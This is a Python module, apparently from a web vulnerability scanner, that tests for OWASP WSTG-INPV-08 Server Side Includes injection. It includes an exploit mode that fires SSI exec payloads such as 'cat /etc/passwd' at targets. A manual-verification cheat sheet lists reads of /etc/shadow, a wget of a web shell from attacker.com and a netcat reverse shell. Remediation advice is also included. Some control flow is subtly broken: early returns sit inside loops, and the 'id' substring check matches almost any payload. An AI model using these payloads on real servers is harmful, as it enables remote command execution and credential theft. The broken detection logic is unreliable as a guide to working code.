# modules/inpv/inpv_08.py
"""
WSTG-INPV-08: Testing for SSI Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import asyncio
from typing import List, Dict, Optional
import urllib.parse
import re

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_08(BaseModule):
    """
    Module de test pour les injections SSI (Server Side Includes)
    Détecte les vulnérabilités dans les directives SSI
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "SSI Injection"
        self.wstg_id = "WSTG-INPV-08"
        self.description = "Test for Server Side Includes injection vulnerabilities"

        # Payloads SSI
        self.payloads = load_payloads('ssi_injection.txt')

        # Extensions de fichiers SSI
        self.ssi_extensions = ['.shtml', '.shtm', '.stm', '.sht', '.ssi']

        # Signatures d'exécution SSI
        self.ssi_signatures = [
        '<!--#echo',
        '<!--#include',
        '<!--#exec',
        '<!--#config',
        '<!--#flastmod',
        '<!--#fsize',
        '<!--#printenv',
        '<!--#set',
        'date -u',
        'ls -la',
        'pwd',
        'whoami',
        'id',
        'uname -a'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections SSI
        """
        self.logger.info(f" Scan SSI Injection sur {self.target}")

        try:
            # 1. Découvrir les pages SSI
            ssi_pages = await self._find_ssi_pages()
            self.logger.info(f" {len(ssi_pages)} pages SSI trouvées")

            # 2. Tester chaque page
            for page in ssi_pages:
                await self._test_ssi_page(page)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Exécution de commandes
        """
        self.logger.info(f" Exploitation SSI sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Tenter d'exécuter des commandes
            cmd_output = await self._execute_command(vuln)

            if cmd_output:
                vuln.confirmed = True
                vuln.severity = Severity.CRITICAL
                vuln.cvss = 8.5
                vuln.command_output = cmd_output
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _find_ssi_pages(self) -> List[str]:
        """
        Trouve les pages avec extensions SSI
        """
        pages = []

        ssi_extensions = ['.shtml', '.stm', '.ssi']
        all_paths = []
        for ext in ssi_extensions:
            for name in ['index', 'default', 'main', 'page']:
                all_paths.append(f'/{name}{ext}')

        async def check_ssi_path(path):
            url = urllib.parse.urljoin(self.target, path)
            try:
                response, status, headers = await asyncio.wait_for(
                    self.http.get(url), timeout=5)
                if status == 200:
                    pages.append(url)
            except Exception:
                pass

        await asyncio.gather(*[check_ssi_path(p) for p in all_paths], return_exceptions=True)

        return pages

    async def _test_ssi_page(self, url: str):
        """
        Teste une page SSI avec différents payloads
        """
        for payload in self.payloads[:10]:
            test_url = f"{url}?test={urllib.parse.quote(payload)}"

            try:
                response, status, headers = await asyncio.wait_for(
                    self.http.get(test_url), timeout=5)

                # Vérifier si le payload s'est exécuté
                if self._is_ssi_executed(response, payload):
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                    name="SSI Injection",
                    description=f"Page {url} is vulnerable to SSI injection",
                    severity=Severity.HIGH,
                    cvss=7.5,
                    url=url,
                    payload=payload,
                    evidence=response[:300],
                    solution=self._get_solution(),
                    references=[
                    "https://owasp.org/www-community/attacks/Server_Side_Includes_Injection",
                    "https://portswigger.net/web-security/ssi-injection"
                    ]
                    )
                    self.vulnerabilities.append(vuln)
                    break

            except Exception as e:
                continue

    def _is_ssi_executed(self, response: str, payload: str) -> bool:
        """
        Vérifie si le payload SSI s'est exécuté
        """
        # Pour les commandes, vérifier les sorties typiques
        if 'date -u' in payload:
            if re.search(r'\d{1,2} \w{3} \d{4}', response):
                return True

        if 'ls -la' in payload:
            if 'drwx' in response or '-rw-' in response:
                return True

        if 'pwd' in payload:
            if '/' in response and len(response) < 100:
                return True

        if 'whoami' in payload or 'id' in payload:
            if 'uid=' in response or 'gid=' in response:
                return True

        if 'uname -a' in payload:
            if 'Linux' in response or 'Darwin' in response:
                return True

        if 'include' in payload and 'file=' in payload:
            if len(response) > 500:
                return True

        for signature in self.ssi_signatures:
            if signature in response:
                return True

        return False

    async def _execute_command(self, vuln: Vulnerability) -> Optional[str]:
        """
        Tente d'exécuter des commandes via SSI
        """
        url = vuln.url

        commands = [
        '<!--#exec cmd="id"-->',
        '<!--#exec cmd="pwd"-->',
        '<!--#exec cmd="uname -a"-->',
        '<!--#exec cmd="cat /etc/passwd"-->',
        '<!--#exec cmd="ls -la"-->'
        ]

        for cmd in commands:
            test_url = f"{url}?test={urllib.parse.quote(cmd)}"

            try:
                response, status, headers = await self.http.get(test_url)

                # Extraire la sortie de la commande
                if self._is_ssi_executed(response, cmd):
                    return response[:500]

            except Exception as e:
                continue

            return None

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle SSI Injection sur {vuln.url}",
        'steps': [
        f"1. Accédez à: {vuln.url}",
        "2. Dans un paramètre, injectez: <!--#echo var=\"DATE_LOCAL\" -->",
        "3. Si la date apparaît, SSI est activé",
        "4. Testez aussi: <!--#exec cmd=\"ls\" -->",
        "5. Si la commande s'exécute, la vulnérabilité est critique",
        "6. Essayez: <!--#include file=\"/etc/passwd\" -->"
        ],
        'ssi_commands': """
        # Informations système
        <!--#exec cmd="id" -->
        <!--#exec cmd="pwd" -->
        <!--#exec cmd="uname -a" -->

        # Lecture de fichiers
        <!--#include file="/etc/passwd" -->
        <!--#include file="/etc/shadow" -->
        <!--#include file="/var/www/html/config.php" -->

        # Variables d'environnement
        <!--#printenv -->
        <!--#echo var="DOCUMENT_ROOT" -->
        <!--#echo var="SERVER_NAME" -->

        # Commandes avancées
        <!--#exec cmd="wget http://attacker.com/shell.php -O /tmp/shell.php" -->
        <!--#exec cmd="nc -e /bin/sh attacker.com 4444" -->
        """,
        'risk': "Exécution de commandes système, lecture de fichiers, RCE",
        'impact': "Compromission totale du serveur, backdoor, pivot"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les injections SSI:

        1. Désactiver SSI si non nécessaire:
        - Dans Apache: Options -Includes
        - Dans Nginx: Ne pas activer le module SSI
        - Dans IIS: Désactiver Server Side Includes

        2. Validation des entrées:
        - Rejeter les caractères '<!--' et '-->'
        - Échapper les balises HTML
        - Liste blanche des caractères autorisés

        3. Configuration sécurisée:
        - Limiter les commandes autorisées
        - Chrooter les exécutions
        - Utiliser IncludesNOEXEC pour désactiver l'exécution

        4. WAF/Règles:
        - Bloquer les patterns SSI
        - Détecter les tentatives d'injection

        5. Principe du moindre privilège:
        - Le serveur web doit tourner avec un utilisateur non privilégié
        - Pas d'accès aux fichiers système sensibles
        """